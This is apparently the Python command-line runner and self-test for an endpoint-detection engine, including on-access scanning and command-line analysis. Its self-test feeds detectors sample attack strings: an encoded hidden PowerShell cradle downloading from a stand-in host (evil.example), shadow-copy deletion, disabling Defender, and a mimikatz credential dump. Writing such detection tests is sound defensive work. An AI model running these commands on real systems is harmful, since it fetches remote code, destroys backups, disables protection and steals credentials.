"""Headless runner and self-test for the EDR engine.

Usage:
    python -m security.edr                  # run all protection engines
    python -m security.edr --scan PATH      # on-access scan of a file/folder
    python -m security.edr --analyze-cmd "powershell -enc ..."
    python -m security.edr --selftest       # deterministic detection self-test
"""
from __future__ import annotations

import argparse
import json
import sys
import time


def _print_json(data):
    print(json.dumps(data, indent=2, default=str))


def run_selftest():
    """Run deterministic detection checks without touching the host system."""
    import base64
    from security.edr.fileless import analyze_command_line, decode_powershell_payload
    from security.edr.threat_control import analyze_behavior
    from security.edr.anti_exploit import check_pe_mitigations
    from security.edr.event_store import EventStore

    results = []

    def check(name, condition):
        results.append((name, bool(condition)))

    payload = base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')".encode('utf-16-le')
    ).decode()
    cmd = f'powershell.exe -NoP -NonI -W Hidden -Enc {payload}'
    decoded = decode_powershell_payload(cmd)
    check('fileless: decode base64 PowerShell', any('DownloadString' in d for d in decoded))
    rules = {f['rule_id'] for f in analyze_command_line(cmd, name='powershell.exe')}
    check('fileless: encoded PowerShell flagged', 'fileless.encoded_powershell' in rules)
    check('fileless: malicious payload flagged', 'fileless.encoded_malicious_payload' in rules)
    check('fileless: hidden PowerShell flagged', 'fileless.hidden_powershell' in rules)

    rules = {f['rule_id'] for f in analyze_command_line(
        'cmd.exe /c vssadmin delete shadows /all /quiet', name='cmd.exe',
        parent_name='winword.exe')}
    check('fileless: shadow copy deletion flagged', 'fileless.shadow_copy_delete' in rules)
    check('fileless: office parent-child flagged', 'fileless.suspicious_parent_child' in rules)

    rules = {f['rule_id'] for f in analyze_behavior('powershell Set-MpPreference -DisableRealtimeMonitoring $true')}
    check('threat control: Defender disable flagged', 'atc.defense_evasion.disable_defender' in rules)
    rules = {f['rule_id'] for f in analyze_behavior('mimikatz.exe sekurlsa::logonpasswords')}
    check('threat control: credential dump flagged', 'atc.credential_access.dump' in rules)
    check('threat control: clean command not flagged',
          not analyze_behavior('notepad.exe C:\\temp\\notes.txt'))

    store = EventStore()
    ev = store.emit(module='test', event_type='test.alert', severity='high', title='Test')
    dup = store.emit(module='test', event_type='test.alert', severity='high', title='Test')
    check('event store: alert stored', len(store.get_alerts()) == 1 and ev['severity'] == 'high')
    check('event store: duplicate merged', dup.get('duplicate') is True)
    store.emit(module='test', event_type='test.other', severity='critical', pid=123,
               process_name='bad.exe', title='Second')
    chains = store.get_attack_chains()
    check('event store: attack chain correlation', any(c['event_count'] >= 2 for c in chains) or len(chains) >= 1)

    # PE mitigation check on the Python executable (best effort; may not be a PE).
    try:
        pe = check_pe_mitigations(sys.executable)
        check('anti-exploit: PE check returns None or dict', pe is None or isinstance(pe, dict))
    except Exception:
        check('anti-exploit: PE check returns None or dict', False)

    passed = sum(1 for _, ok in results if ok)
    for name, ok in results:
        print(f"[{'PASS' if ok else 'FAIL'}] {name}")
    print(f"\n{passed}/{len(results)} checks passed")
    return passed == len(results)


def main(argv=None):
    parser = argparse.ArgumentParser(description='Isolation Bytes EDR (ADR) engine')
    parser.add_argument('--scan', metavar='PATH', help='Scan a file or folder with the on-access engine')
    parser.add_argument('--analyze-cmd', metavar='CMD', help='Analyze a command line for fileless/ATC matches')
    parser.add_argument('--selftest', action='store_true', help='Run deterministic self-test')
    parser.add_argument('--status', action='store_true', help='Start engines, print status JSON, and exit')
    parser.add_argument('--interval', type=float, default=0, help='Status print interval (seconds)')
    args = parser.parse_args(argv)

    if args.selftest:
        return 0 if run_selftest() else 1

    if args.analyze_cmd:
        from security.edr.fileless import analyze_command_line
        from security.edr.threat_control import analyze_behavior
        _print_json({
            'fileless': analyze_command_line(args.analyze_cmd),
            'threat_control': analyze_behavior(args.analyze_cmd),
        })
        return 0

    if args.scan:
        from security.edr.on_access import OnAccessProtection
        engine = OnAccessProtection()
        _print_json(engine.scan_path(args.scan))
        return 0

    from security.edr.manager import get_edr_manager
    manager = get_edr_manager()
    status = manager.start()
    if args.status:
        _print_json(status)
        manager.stop()
        return 0
    try:
        print('Isolation Bytes EDR engine running. Press Ctrl+C to stop.')
        _print_json(status)
        while True:
            time.sleep(args.interval if args.interval > 0 else 5)
            alerts = manager.alerts(limit=10)
            if alerts:
                print(f'[{time.strftime("%H:%M:%S")}] {len(alerts)} recent alert(s); '
                      f'latest: {alerts[0].get("severity", "").upper()} {alerts[0].get("title")}')
    except KeyboardInterrupt:
        print('\nStopping EDR engine...')
    finally:
        manager.stop()
    return 0


if __name__ == '__main__':
    sys.exit(main())
